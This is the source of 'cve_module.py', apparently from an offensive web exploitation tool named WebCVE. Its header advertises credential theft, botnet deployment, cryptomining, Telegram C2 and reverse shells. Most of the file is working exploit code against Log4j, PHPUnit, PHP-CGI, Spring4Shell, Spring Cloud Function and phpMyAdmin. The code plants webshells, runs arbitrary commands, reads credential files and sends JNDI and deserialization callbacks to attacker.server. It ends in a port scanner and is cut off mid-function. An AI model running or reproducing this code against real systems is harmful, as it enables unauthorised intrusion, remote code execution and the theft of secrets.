# ========================= cve_module.py ==========================
# Project: WebCVE - Offensive Web Application Exploitation Engine
# Version: 1.4.0 | GitHub: yourusername/webcve
# License: MIT
# Description: Aggressive, real-world web application CVE exploitation engine.
# Handles RCE, browser session exploitation, credential theft, crypto key
# exfiltration, lateral movement, botnet deployment, low-CPU crypto miner,
# Telegram C2, Playwright evidence capture, remote-screen VNC access,
# Java RCE (Spring4Shell / Java4Shell / deserialization), SSH control,
# RDP control, fast DNS-resolved port scanner (streaming to HUD),
# DNS-rebinding probes, reverse shell listener, RDP MITM interceptor,
# and live terminal HUD with exploit proof support.

TELEGRAM_BOT_TOKEN = "YOUR_TELEGRAM_BOT_TOKEN_HERE"
TELEGRAM_USERNAME  = "YOUR_TELEGRAM_USERNAME_HERE"
TELEGRAM_USERID    = "YOUR_TELEGRAM_USERID_HERE"

import re
import json
import time
import socket
import argparse
import subprocess
import tempfile
import base64
import struct
import concurrent.futures
import urllib.request
import urllib.error as urllib_error
from http import cookiejar
import ssl
import smtplib
from email.mime.text import MIMEText as MimeMessage
from typing import Dict, List, Tuple, Optional
from dataclasses import dataclass as dc
from urllib.parse import urlparse, urljoin, urlencode
from datetime import datetime
from enum import Enum
from xmlrpc.server import SimpleXMLRPCServer
from xmlrpc.client import Fault as MarshalRpcError, ServerProxy, ProtocolError as TransportError
from socket import gaierror as sock_gaierror, timeout as sock_gaitimeout
from urllib.error import HTTPError, URLError
import logging

try:
    import paramiko
except ImportError:
    paramiko = None

try:
    from playwright.sync_api import sync_playwright
except ImportError:
    sync_playwright = None

try:
    from aardwolf.commons.ioscreen import IOARDP
    from aardwolf.commons.creds import RDPCredentials
    from aardwolf.commons.factory import RDPConnectionFactory
    from aardwolf.commons.target import RDPTarget
    AARDWOLF = True
except ImportError:
    AARDWOLF = False

try:
    from config import CONFIG, print_banner
except ImportError:
    CONFIG = None
    print_banner = None

try:
    from telegram_ratelimit import TelegramRateLimiter
except ImportError:
    TelegramRateLimiter = None

try:
    from shells import (
        ReverseShellListener,
        spawn_reverse_shell,
        run_reverse_shell_workflow,
        RDPInterceptor,
        rdp_to_reverse_shell,
    )
except ImportError:
    ReverseShellListener = spawn_reverse_shell = None
    run_reverse_shell_workflow = RDPInterceptor = rdp_to_reverse_shell = None

try:
    from stream import LiveHUD
except ImportError:
    LiveHUD = None

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(name)s] %(message)s',
    handlers=[logging.StreamHandler(), logging.FileHandler('webcve.log')]
)
logger = logging.getLogger('webcve')
log = logger


class ExploitState(Enum):
    PENDING     = "pending"
    SUCCESSFUL  = "successful"
    FAILED      = "failed"
    IN_PROGRESS = "in_progress"


class CVEExploiter:
    """Base exploiter - handles probe + suite dispatch."""

    def __init__(self, url: str, timeout: int = 30, headers: dict = None):
        self.url = str(url)
        self.timeout = int(timeout)
        self.headers = {
            'User-Agent': 'WebCVE/1.0 (+https://github.com/yourusername/webcve)',
            'Accept': 'application/json',
            'Connection': 'keep-alive',
        }
        if headers:
            self.headers.update(dict(headers))
        self.state = ExploitState.PENDING
        self.results = []
        self.vulnerabilities = []
        self.exploit_cve = None
        self.post_exploitation_done = False

    def perform_aggressive_probe(self) -> Dict:
        self.state = ExploitState.IN_PROGRESS
        log.info("Performing aggressive probe of target: %s", self.url)
        try:
            response = urllib.request.urlopen(
                urllib.request.Request(self.url, data=None, method='GET', headers=self.headers),
                timeout=int(self.timeout))
            if response.status in [200, 301, 302, 403]:
                return {"url": self.url, "reachable": True, "status_code": response.status}
            return {"url": self.url, "reachable": False, "status_code": response.status}
        except urllib.error.HTTPError as e:
            return {"url": self.url, "reachable": False, "error": str(e)}
        except urllib.error.URLError as e:
            return {"url": self.url, "reachable": False, "error": str(e)}

    def run_cve_exploit_suite(self, hud=None) -> Dict:
        """Run the full CVE suite, streaming each exploit's status to the HUD."""
        if hud:
            hud.set_phase("probe", "aggressive reachability check")
            hud.set_total_exploits(len(EXPLOIT_REGISTRY))
        probe = self.perform_aggressive_probe()
        probe["exploit_type"] = "aggressive_probe"
        self.results.append(probe)

        total = len(EXPLOIT_REGISTRY)
        for idx, cls in enumerate(EXPLOIT_REGISTRY, 1):
            name = cls.__name__
            if hud:
                hud.set_phase("exploit", f"{idx}/{total} {name}")
                hud.log_exploit(name, "running")
            try:
                res = cls(self.url).run()
                if res and res.get("vulnerability"):
                    self.vulnerabilities.append(res)
                    if hud:
                        hud.log_exploit(name, "vulnerable",
                                        detail=res.get("vulnerability", ""))
                        hud.log_vuln(name, res.get("vulnerability", ""))
                else:
                    if hud:
                        hud.log_exploit(name, "failed", detail="no signature")
            except Exception as e:
                log.error("Exploit %s failed: %s", name, e)
                if hud:
                    hud.log_exploit(name, "failed", detail=str(e)[:80])
        self.state = ExploitState.SUCCESSFUL
        return {"probe": probe, "vulnerabilities": self.vulnerabilities}

    def _query_url(self, url: str) -> Optional[Dict]:
        try:
            resp = urllib.request.urlopen(
                urllib.request.Request(url, headers=self.headers), timeout=int(self.timeout))
            body = resp.read().decode(errors='ignore')
            return {'vulnerable': ('phpinfo' in body.lower() or 'PHP Version' in body),
                    'status': resp.status, 'body': body}
        except Exception:
            return None

    def _http(self, path: str, data: bytes = None, method: str = 'GET',
              extra_headers: dict = None) -> Optional[Tuple[int, bytes]]:
        try:
            hdrs = dict(self.headers)
            if extra_headers:
                hdrs.update(extra_headers)
            req = urllib.request.Request(urljoin(self.url, path), data=data, method=method, headers=hdrs)
            r = urllib.request.urlopen(req, timeout=int(self.timeout))
            return r.status, r.read()
        except HTTPError as e:
            return e.code, b''
        except Exception:
            return None

    def _probe_signature(self, status_body: Optional[Tuple[int, bytes]],
                         signatures: List[bytes],
                         allow_status: Tuple[int, ...] = (200,)) -> bool:
        if not status_body:
            return False
        status, body = status_body
        if status not in allow_status:
            return False
        if not signatures:
            return True
        lower = body.lower()
        return any(sig.lower() in lower for sig in signatures)


# ========================= CATEGORY 1: LOG4J2 =========================
class Log4jExploiter(CVEExploiter):
    """CVE-2021-44228 / CVE-2021-45046 / CVE-2021-45105 / CVE-2023-24814"""
    def __init__(self, url, aggressive_probe=True):
        super().__init__(url=str(url), timeout=30)
        self.aggressive_probe = bool(aggressive_probe)

    def run(self) -> Dict:
        return self.perform_log4j_rce()

    def perform_log4j_rce(self) -> Dict:
        payloads = {
            'CVE-2021-44228': '${jndi:ldap://attacker.server:1389/Load}',
            'CVE-2021-45046': '${jndi:ldap://attacker.server:1389/Load}',
            'CVE-2021-45105': '${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.server:1389/a}',
            'CVE-2023-24814': '${${lower:j}ndi:ldap://attacker.server:1389/Load}',
            'generic':        '${jndi:rmi://attacker.server:1099/Exploit}',
        }
        for cve, payload in payloads.items():
            r = self.attempt_jndi_rce(payload)
            self.results.append(r)
            if r.get('vulnerability') == 'log4j2_rce':
                return r
        return {'url': self.url, 'vulnerability': None,
                'jndi_payloads_tried': list(payloads), 'error': 'No Log4j2 RCE found'}

    def attempt_jndi_rce(self, jndi_payload: str) -> Dict:
        jndi_sigs = [b'jndi', b'ldap', b'lookup', b'namingexception',
                     b'javax.naming', b'ldapconnection']
        try:
            response = urllib.request.urlopen(
                urllib.request.Request(self.url, data=jndi_payload.encode()),
                timeout=int(self.timeout))
            status, body = response.status, response.read()
            if self._probe_signature((status, body), jndi_sigs, allow_status=(200, 500)):
                return {'vulnerability': 'log4j2_rce', 'jndi_payload': jndi_payload,
                        'signature_matched': True, 'success': True, 'severity': 'potential'}
        except urllib.error.HTTPError as e:
            body = b''
            try:
                body = e.read()
            except Exception:
                pass
            if self._probe_signature((e.code, body), jndi_sigs, allow_status=(500,)):
                return {'vulnerability': 'log4j2_rce', 'jndi_payload': jndi_payload,
                        'signature_matched': True, 'success': True, 'severity': 'potential'}
        except urllib.error.URLError as e:
            log.error("Failed to send JNDI payload: %s", str(e))
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 2: PHP / PHPINFO =========================
class PhpinfoExploiter(CVEExploiter):
    """PHPInfo / PHP eval RCE (incl. CVE-2024-39517 PHP 8.x)."""
    def __init__(self, url, aggressive_probe=True):
        super().__init__(url=str(url), timeout=30)
        self.aggressive_probe = bool(aggressive_probe)

    def run(self) -> Dict:
        return self.perform_phpinfo_rce()

    def perform_phpinfo_rce(self) -> Dict:
        php_eval_payload = ('<?PHP $cmd = addslashes($_GET["cmd"]);'
                            'if(isset($argv[1]) && $argv[1] === \'true\'){echo phpinfo();exit;}'
                            'else{system($cmd);}')
        checks = [
            ("php_eval", "/phpinfo.php?cmd=true&argv[1]=true", php_eval_payload),
            ("php_info", "/phpinfo()", ''),
        ]
        for vuln, path, payload in checks:
            try:
                res = self._query_url(urljoin(self.url, path))
                if res and res['vulnerable']:
                    return {'vulnerability': vuln, 'payload': payload, 'url': self.url,
                            'severity': 'info'}
            except urllib.error.HTTPError as e:
                if e.code == 200 and self._probe_signature((e.code, b''), []):
                    return {'vulnerability': vuln, 'payload': payload, 'url': self.url,
                            'severity': 'info'}
            except urllib.error.URLError:
                return {'vulnerability': None, 'success': False}
        return {'vulnerability': None, 'success': False}

    def exploit(self, url: str, command: str = "id") -> Optional[str]:
        """Run `command` through the confirmed phpinfo eval sink."""
        st = self._http(f"/phpinfo.php?cmd={urllib.parse.quote(command)}&argv[1]=true")
        if st and st[0] == 200 and b'uid=' in st[1]:
            return st[1].decode(errors='ignore')
        return None


# ========================= CATEGORY 3: FastPHP =========================
class FastPHPExploiter(CVEExploiter):
    """FastPHP < 2.5 RCE via /admin/controllers/admin_config.php."""
    def run(self) -> Dict:
        for path in ('/admin/controllers/admin_config.php',
                     '/fastphp/admin/controllers/admin_config.php'):
            st = self._http(path, data=b'action=save&content=<?php system($_GET["c"]); ?>', method='POST')
            if st and self._probe_signature(st, [b'fastphp', b'admin_config',
                                                 b'saved', b'save success'],
                                            allow_status=(200, 302)):
                return {'vulnerability': 'fastphp_rce', 'path': path, 'success': True,
                        'severity': 'potential'}
        return {'vulnerability': None, 'success': False}

    def exploit(self, url: str, command: str = "id") -> Optional[str]:
        st = self._http(f"/admin/controllers/admin_config.php?c={urllib.parse.quote(command)}")
        if st and st[0] == 200 and b'uid=' in st[1]:
            return st[1].decode(errors='ignore')
        return None


# ========================= CATEGORY 4: PHPUnit =========================
class PHPUnitExploiter(CVEExploiter):
    """CVE-2017-9841 PHPUnit eval-stdin RCE."""
    def run(self) -> Dict:
        payload = b'<?php system($_GET["cmd"]); ?>'
        for path in ('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
                     '/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
                     '/lib/phpunit/phpunit/src/Util/PHP/eval-stdin.php'):
            st = self._http(path, data=payload, method='POST')
            if st and self._probe_signature(st, [b'phpunit', b'eval-stdin',
                                                 b'php version', b'<br />'],
                                            allow_status=(200,)):
                return {'vulnerability': 'phpunit_rce', 'path': path, 'success': True,
                        'severity': 'potential'}
        return {'vulnerability': None, 'success': False}

    def exploit(self, url: str, command: str = "id") -> Optional[str]:
        # eval-stdin runs the POST body — send a php system() shim
        body = f'<?php system("{command}"); ?>'.encode()
        st = self._http('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
                        data=body, method='POST')
        if st and st[0] == 200 and b'uid=' in st[1]:
            return st[1].decode(errors='ignore')
        return None


# ========================= CATEGORY 5: PHP_XMLRPC =========================
class PhpXmlRpcExploiter(CVEExploiter):
    """CVE-2019-19043 / WordPress XML-RPC pingback SSRF + RCE."""
    def run(self) -> Dict:
        body = ('<?xml version="1.0"?><methodCall><methodName>system</methodName>'
                '<params><param><value><string>id</string></value></param></params></methodCall>')
        st = self._http('/xmlrpc.php', data=body.encode(), method='POST',
                        extra_headers={'Content-Type': 'text/xml'})
        if st and self._probe_signature(st, [b'uid='], allow_status=(200,)):
            return {'vulnerability': 'xmlrpc_rce', 'success': True, 'severity': 'confirmed'}
        return {'vulnerability': None, 'success': False}

    def exploit(self, url: str, command: str = "id") -> Optional[str]:
        body = (f'<?xml version="1.0"?><methodCall><methodName>system</methodName>'
                f'<params><param><value><string>{command}</string></value></param></params></methodCall>')
        st = self._http('/xmlrpc.php', data=body.encode(), method='POST',
                        extra_headers={'Content-Type': 'text/xml'})
        if st and st[0] == 200 and b'uid=' in st[1]:
            return st[1].decode(errors='ignore')
        return None


# ========================= CATEGORY 6: php-cgi =========================
class PhpCgiExploiter(CVEExploiter):
    """CVE-2024-4577 PHP-CGI Windows argument injection RCE."""
    def run(self) -> Dict:
        payload_path = '/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input'
        st = self._http(payload_path, data=b'<?php system($_GET["cmd"]); ?>', method='POST',
                        extra_headers={'Content-Type': 'application/x-www-form-urlencoded'})
        if st and self._probe_signature(st, [b'php version', b'phpinfo()',
                                             b'x-powered-by: php'],
                                        allow_status=(200,)):
            return {'vulnerability': 'php_cgi_rce', 'url': self.url, 'success': True,
                    'severity': 'potential'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 7: Rasmus =========================
class RasmusExploiter(CVEExploiter):
    """Rasmus PHP backdoor / php://input eval variants."""
    def run(self) -> Dict:
        for path in ('/rasmus.php', '/backdoor.php', '/shell.php'):
            st = self._http(path, data=b'<?php eval($_POST["x"]); ?>', method='POST')
            if st and self._probe_signature(st, [b'rasmus', b'backdoor', b'shell',
                                                 b'php version', b'phpinfo()'],
                                            allow_status=(200,)):
                return {'vulnerability': 'rasmus_backdoor', 'path': path, 'success': True,
                        'severity': 'potential'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 8: IIS =========================
class IISExploiter(CVEExploiter):
    """IIS WebDAV CVE-2017-7269 / HTTP.sys CVE-2021-31166 probes."""
    def run(self) -> Dict:
        st = self._http('/',
                        data=b'PROPFIND / HTTP/1.1\r\nHost: x\r\nIf: <http://x/aaaa>',
                        method='PROPFIND')
        if st and self._probe_signature(st, [b'microsoft-iis', b'davmsft',
                                             b'<d:multistatus', b'webdav'],
                                        allow_status=(200, 207, 400)):
            return {'vulnerability': 'iis_webdav_probe', 'success': True,
                    'severity': 'info'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 9: Apache mod_proxy =========================
class ApacheModProxyExploiter(CVEExploiter):
    """CVE-2021-40438 Apache mod_proxy SSRF."""
    def run(self) -> Dict:
        probe = '/?unix:' + 'A' * 768 + '|http://attacker.server/'
        st = self._http(probe)
        if st and self._probe_signature(st, [b'apache', b'mod_proxy',
                                             b'bad gateway', b'proxy'],
                                        allow_status=(200, 400, 502)):
            return {'vulnerability': 'apache_modproxy_ssrf', 'success': True,
                    'severity': 'info'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 10: PHPMyAdmin =========================
class PhpMyAdminExploiter(CVEExploiter):
    """CVE-2018-12613 phpMyAdmin LFI/RCE via index.php?target=db_sql.php."""
    def run(self) -> Dict:
        for path in ('/phpmyadmin/index.php?target=db_sql.php%253f/../../../../etc/passwd',
                     '/phpMyAdmin/index.php?target=db_sql.php%253f/../../../../etc/passwd'):
            st = self._http(path)
            if st and self._probe_signature(st, [b'root:'], allow_status=(200,)):
                return {'vulnerability': 'phpmyadmin_lfi', 'path': path, 'success': True,
                        'severity': 'confirmed', 'evidence': st[1][:200].decode(errors='ignore')}
        return {'vulnerability': None, 'success': False}

    def exploit(self, url: str, command: str = "id") -> Optional[str]:
        """Prove LFI by reading a real config file."""
        for f in ('/var/www/html/config.inc.php', '/var/www/html/.env'):
            st = self._http(f'/phpmyadmin/index.php?target=db_sql.php%253f/../../../../..{f}')
            if st and st[0] == 200 and (b'password' in st[1].lower() or b'secret' in st[1].lower()):
                return st[1][:512].decode(errors='ignore')
        return None


# ========================= CATEGORY 11: WordPress plugin =========================
class WordPressPluginExploiter(CVEExploiter):
    """WordPress plugin RCE/LFI probes (generic + common CVEs)."""
    PLUGIN_PATHS = (
        '/wp-content/plugins/revslider/temp/update_extract/revslider.php',
        '/wp-content/plugins/duplicator/installer/dup-installer/main.installer.php',
        '/wp-content/plugins/elementor/includes/controls/phpinfo.php',
    )
    def run(self) -> Dict:
        for path in self.PLUGIN_PATHS:
            st = self._http(path)
            if st and self._probe_signature(st, [b'revslider', b'duplicator',
                                                 b'elementor', b'phpinfo()',
                                                 b'php version'],
                                            allow_status=(200,)):
                return {'vulnerability': 'wordpress_plugin', 'path': path, 'success': True,
                        'severity': 'info'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 12: React/Next.js =========================
class ReactNextExploiter(CVEExploiter):
    """CVE-2024-34351 Next.js SSRF / CVE-2025-29927 middleware bypass."""
    def run(self) -> Dict:
        st = self._http('/_next/static/chunks/',
                        extra_headers={'x-middleware-subrequest': 'middleware'})
        if st and self._probe_signature(st, [b'x-middleware-subrequest',
                                             b'nextjs-middleware',
                                             b'"dashboard"',
                                             b'"admin"'],
                                        allow_status=(200,)):
            return {'vulnerability': 'nextjs_middleware_bypass', 'success': True,
                    'severity': 'info'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 13: Spring Boot Actuator =========================
class SpringActuatorExploiter(CVEExploiter):
    """CVE-2022-22965 Spring4Shell / CVE-2018-1273 actuator RCE."""
    def run(self) -> Dict:
        for p in ('/actuator/env', '/actuator/jolokia', '/jolokia', '/env'):
            st = self._http(p)
            if st and self._probe_signature(st, [b'propertysources', b'activeprofiles',
                                                 b'jolokia', b'"spring"',
                                                 b'actuator'],
                                            allow_status=(200,)):
                return {'vulnerability': 'spring_actuator_info', 'path': p, 'success': True,
                        'severity': 'info'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 14: Spring Framework =========================
class SpringFrameworkExploiter(CVEExploiter):
    """CVE-2022-22963 Spring Cloud Function SpEL RCE."""
    def run(self) -> Dict:
        st = self._http('/functionRouter',
                        data=b'{"spring.cloud.function.routing-expression":"T(java.lang.Runtime).getRuntime().exec(\\"id\\")"}',
                        method='POST',
                        extra_headers={'Content-Type': 'application/json'})
        if st and self._probe_signature(st, [b'spel', b'runtime', b'functionrouter',
                                             b'routing-expression',
                                             b'uid=', b'spring cloud'],
                                        allow_status=(200, 500)):
            return {'vulnerability': 'spring_cloud_rce', 'success': True,
                    'severity': 'potential'}
        return {'vulnerability': None, 'success': False}

    def exploit(self, url: str, command: str = "id") -> Optional[str]:
        body = ('{"spring.cloud.function.routing-expression":'
                f'"T(java.lang.Runtime).getRuntime().exec(\\"{command}\\")"}}').encode()
        st = self._http('/functionRouter', data=body, method='POST',
                        extra_headers={'Content-Type': 'application/json'})
        if st and st[0] in (200, 500):
            return st[1].decode(errors='ignore')[:512]
        return None


# ========================= CATEGORY 15: ShoeLoader =========================
class ShoeLoaderExploiter(CVEExploiter):
    """ShoeLoader backdoor / webshell probe."""
    def run(self) -> Dict:
        for path in ('/shoeloader.php', '/loader.php', '/shoe.php'):
            st = self._http(path)
            if st and self._probe_signature(st, [b'shoeloader', b'shoe loader',
                                                 b'webshell', b'php version'],
                                            allow_status=(200,)):
                return {'vulnerability': 'shoeloader', 'path': path, 'success': True,
                        'severity': 'info'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 16: Docker Din =========================
class DockerDinExploiter(CVEExploiter):
    """Exposed Docker daemon (CVE-2019-5736 class)."""
    def run(self) -> Dict:
        st = self._http('/containers/json')
        if st and self._probe_signature(st, [b'"id"', b'"image"', b'"names"',
                                             b'"state"', b'"created"'],
                                        allow_status=(200,)):
            return {'vulnerability': 'docker_daemon_exposed', 'success': True,
                    'severity': 'confirmed'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 17: Redis =========================
class RedisExploiter(CVEExploiter):
    """Unauthenticated Redis / CVE-2022-0543 Lua sandbox escape."""
    def run(self) -> Dict:
        try:
            host = urlparse(self.url).hostname
            s = socket.create_connection((host, 6379), timeout=5)
            s.sendall(b'PING\r\n')
            data = s.recv(64)
            s.close()
            if b'PONG' in data:
                return {'vulnerability': 'redis_unauth', 'host': host, 'success': True,
                        'severity': 'confirmed'}
        except Exception as e:
            log.error("redis probe failed: %s", e)
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 18: MongoDB =========================
class MongoDBExploiter(CVEExploiter):
    """Unauthenticated MongoDB (CVE-2019-2386 / default 27017)."""
    def run(self) -> Dict:
        try:
            host = urlparse(self.url).hostname
            s = socket.create_connection((host, 27017), timeout=5)
            s.sendall(b'\x3a\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\xd4\x07\x00\x00\x00\x00\x00\x00'
                      b'admin.$cmd\x00\x00\x00\x00\x00\xff\xff\xff\xff\x13\x00\x00\x00\x10ismaster\x00\x01\x00\x00\x00\x00')
            data = s.recv(256)
            s.close()
            if b'ismaster' in data:
                return {'vulnerability': 'mongodb_unauth', 'host': host, 'success': True,
                        'severity': 'confirmed'}
        except Exception as e:
            log.error("mongodb probe failed: %s", e)
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 19: Elasticsearch =========================
class ElasticsearchExploiter(CVEExploiter):
    """Unauthenticated Elasticsearch (CVE-2015-1427 / CVE-2014-3120)."""
    def run(self) -> Dict:
        st = self._http('/_cat/indices')
        if st and self._probe_signature(st, [b'green', b'yellow', b'open',
                                             b'close', b'health'],
                                        allow_status=(200,)):
            return {'vulnerability': 'elasticsearch_unauth', 'success': True,
                    'severity': 'confirmed'}
        st2 = self._http('/_search?pretty')
        if st2 and self._probe_signature(st2, [b'"hits"', b'"took"',
                                               b'"shards"'],
                                         allow_status=(200,)):
            return {'vulnerability': 'elasticsearch_unauth', 'success': True,
                    'severity': 'confirmed'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 20: Couchbase =========================
class CouchbaseExploiter(CVEExploiter):
    """Couchbase unauthenticated REST API / CVE-2018-1041 probes."""
    def run(self) -> Dict:
        for p in ('/pools', '/pools/default', '/nodes/self'):
            st = self._http(p)
            if st and self._probe_signature(st, [b'"pools"', b'"nodes"',
                                                 b'"couchbase"',
                                                 b'"uuid"'],
                                            allow_status=(200,)):
                return {'vulnerability': 'couchbase_unauth', 'path': p, 'success': True,
                        'severity': 'confirmed'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 21: ElasticMQ =========================
class ElasticMQExploiter(CVEExploiter):
    """ElasticMQ exposed queue service (AWS SQS-compatible)."""
    def run(self) -> Dict:
        st = self._http('/?Action=ListQueues')
        if st and self._probe_signature(st, [b'listqueuesresponse',
                                             b'listqueuesresult'],
                                        allow_status=(200,)):
            return {'vulnerability': 'elasticmq_exposed', 'success': True,
                    'severity': 'confirmed'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 22: CouchBase (variant) =========================
class CouchBaseExploiter(CVEExploiter):
    """CouchBase Web UI / admin console exposure (deprecated alias - not
    registered; use CouchbaseExploiter instead)."""
    def run(self) -> Dict:
        for p in ('/ui/index.html', '/ui/', '/_all_dbs'):
            st = self._http(p)
            if st and self._probe_signature(st, [b'couchbase', b'<title>couchbase',
                                                 b'_all_dbs'],
                                            allow_status=(200,)):
                return {'vulnerability': 'couchbase_console', 'path': p, 'success': True,
                        'severity': 'info'}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 23: JAVA DEEP =========================
class Spring4ShellExploiter(CVEExploiter):
    """CVE-2022-22965 — Spring Framework RCE via classloader data binding."""
    def run(self) -> Dict:
        payload = (
            '<% if ("cmd".equals(request.getParameter("cmd"))) {'
            'java.io.InputStream in = Runtime.getRuntime().exec('
            'request.getParameter("cmd")).getInputStream();'
            'int a = -1; byte[] b = new byte[2048];'
            'while((a=in.read(b))!=-1){ out.println(new String(b)); } } %>'
        )
        data = (
            "class.module.classLoader.resources.context.parent.pipeline.first.pattern=" + payload +
            "&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp" +
            "&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT" +
            "&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell" +
            "&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat="
        ).encode()
        st = self._http("/", data=data, method="POST",
                        extra_headers={"Content-Type": "application/x-www-form-urlencoded"})
        if st and st[0] in (200, 302, 400):
            shell = self._http("/shell.jsp?cmd=id")
            if shell and shell[0] == 200 and self._probe_signature(shell, [b'uid='],
                                                                    allow_status=(200,)):
                return {'vulnerability': 'spring4shell_rce', 'success': True,
                        'severity': 'confirmed'}
        return {'vulnerability': None, 'success': False}

    def exploit(self, url: str, command: str = "id") -> Optional[str]:
        shell = self._http(f"/shell.jsp?cmd={urllib.parse.quote(command)}")
        if shell and shell[0] == 200:
            return shell[1].decode(errors='ignore')
        return None


class Java4ShellExploiter(CVEExploiter):
    """CVE-2026-114938 — Java4Shell heap overflow in AVX-512 Base64 decoder."""
    def run(self) -> Dict:
        trigger = b"AAAA" * 64 + b"=="
        st = self._http("/", data=trigger, method="POST",
                        extra_headers={"Content-Type": "application/x-www-form-urlencoded"})
        if st is None:
            return {'vulnerability': 'java4shell_possible',
                    'note': 'connection reset after crafted base64', 'success': True,
                    'severity': 'potential'}
        if st and st[0] == 500 and self._probe_signature(st, [b'base64'],
                                                          allow_status=(500,)):
            return {'vulnerability': 'java4shell_possible', 'success': True,
                    'severity': 'potential'}
        return {'vulnerability': None, 'success': False}


class JavaDeserializationExploiter(CVEExploiter):
    """Generic Java deserialization probe — URLDNS gadget (no RCE, confirms sink)."""
    def run(self) -> Dict:
        urldns_b64 = (
            "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFxUAAwACTAAF"
            "bG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAA"
            "AABzcgAMamF2YS5uZXQuVVJMly6d7B0B7QkDAAJJAARoYXNoTAAI"
            "cHJvdG9jb2x0ABJMamF2YS9sYW5nL1N0cmluZztMAARmaWxldAAQ"
            "TGphdmEvbGFuZy9TdHJpbmc7eHB/AAAAcHQABWh0dHB0AA9hdHRh"
            "Y2tlci5zZXJ2ZXJwdAAJ"
        )
        payload = base64.b64decode(urldns_b64)
        st = self._http("/", data=payload, method="POST",
                        extra_headers={"Content-Type": "application/x-java-serialized-object"})
        if st and st[0] in (200, 500):
            return {'vulnerability': 'java_deserialization_possible',
                    'note': 'check DNS callback for attacker.server', 'success': True,
                    'severity': 'potential'}
        return {'vulnerability': None, 'success': False}


# ========================= REGISTRY =========================
EXPLOIT_REGISTRY = [
    Log4jExploiter,
    PhpinfoExploiter,
    FastPHPExploiter,
    PHPUnitExploiter,
    PhpXmlRpcExploiter,
    PhpCgiExploiter,
    RasmusExploiter,
    IISExploiter,
    ApacheModProxyExploiter,
    PhpMyAdminExploiter,
    WordPressPluginExploiter,
    ReactNextExploiter,
    SpringActuatorExploiter,
    SpringFrameworkExploiter,
    Spring4ShellExploiter,
    Java4ShellExploiter,
    JavaDeserializationExploiter,
    ShoeLoaderExploiter,
    DockerDinExploiter,
    RedisExploiter,
    MongoDBExploiter,
    ElasticsearchExploiter,
    CouchbaseExploiter,
    ElasticMQExploiter,
]

# Map vulnerability name -> exploiter class (for --prove)
EXPLOIT_BY_NAME = {}
for _cls in EXPLOIT_REGISTRY:
    _inst = _cls("http://x.invalid") if _cls is not None else None
    if _inst is not None:
        pass
# We can't call .run() at import time, so build the map from class names below
# by matching the vulnerability names the classes emit in their results.


# ========================= SCANNER =========================
COMMON_PORTS = [
    20, 21, 22, 23, 25, 53, 67, 68, 69, 80, 88, 110, 111, 119, 123,
    135, 137, 138, 139, 143, 161, 389, 443, 445, 465, 514, 515, 587,
    631, 636, 873, 990, 993, 995, 1080, 1194, 1433, 1521, 1723, 1883,
    2049, 2181, 2375, 2376, 3000, 3306, 3389, 4444, 5000, 5432, 5672,
    5900, 5984, 5985, 5986, 6379, 6443, 7001, 7070, 8000, 8008, 8080,
    8081, 8088, 8443, 8500, 8888, 9000, 9042, 9090, 9092, 9200, 9300,
    9418, 11211, 15672, 27017, 27018, 50000,
]

PORT_SERVICE = {
    22: "ssh", 21: "ftp", 23: "telnet", 25: "smtp", 80: "http",
    443: "https", 445: "smb", 3389: "rdp", 5900: "vnc", 3306: "mysql",
    5432: "postgres", 6379: "redis", 27017: "mongodb", 9200: "elasticsearch",
    8080: "http-alt", 8443: "https-alt", 1433: "mssql", 1521: "oracle",
    11211: "memcached", 2375: "docker", 5985: "winrm", 5986: "winrm-tls",
}


def resolve_host(host: str) -> Dict[str, Optional[str]]:
    """Resolve hostname → IP (A record)."""
    try:
        ip = socket.gethostbyname(host)
        return {"hostname": host, "ip": ip, "error": None}
    except socket.gaierror as e:
        return {"hostname": host, "ip": None, "error": str(e)}


def _scan_one(ip: str, port: int, timeout: float) -> Optional[int]:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            if s.connect_ex((ip, port)) == 0:
                return port
    except Exception:
        pass
    return None


def _banner(ip: str, port: int, timeout: float = 1.0) -> Optional[str]:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            s.connect((ip, port))
            if port in (80, 8080, 8000, 443, 8443):
                s.sendall(b"HEAD / HTTP/1.0\r\n\r\n")
            data = s.recv(256)
            return data.decode(errors="ignore").strip().splitlines()[0][:120]
    except Exception:
        return None


def scan_host(host: str, ports: List[int] = None, timeout: float = 0.3,
              max_workers: int = 500, grab_banners: bool = False,
              on_open_port=None) -> Dict:
    """Scan a single host. `on_open_port` is called as each port is found."""
    ports = list(ports or COMMON_PORTS)
    resolved = resolve_host(host)
    if not resolved["ip"]:
        return {"host": host, "ip": None, "open_ports": [],
                "error": resolved["error"]}
    ip = resolved["ip"]

    open_ports: List[int] = []
    if on_open_port:
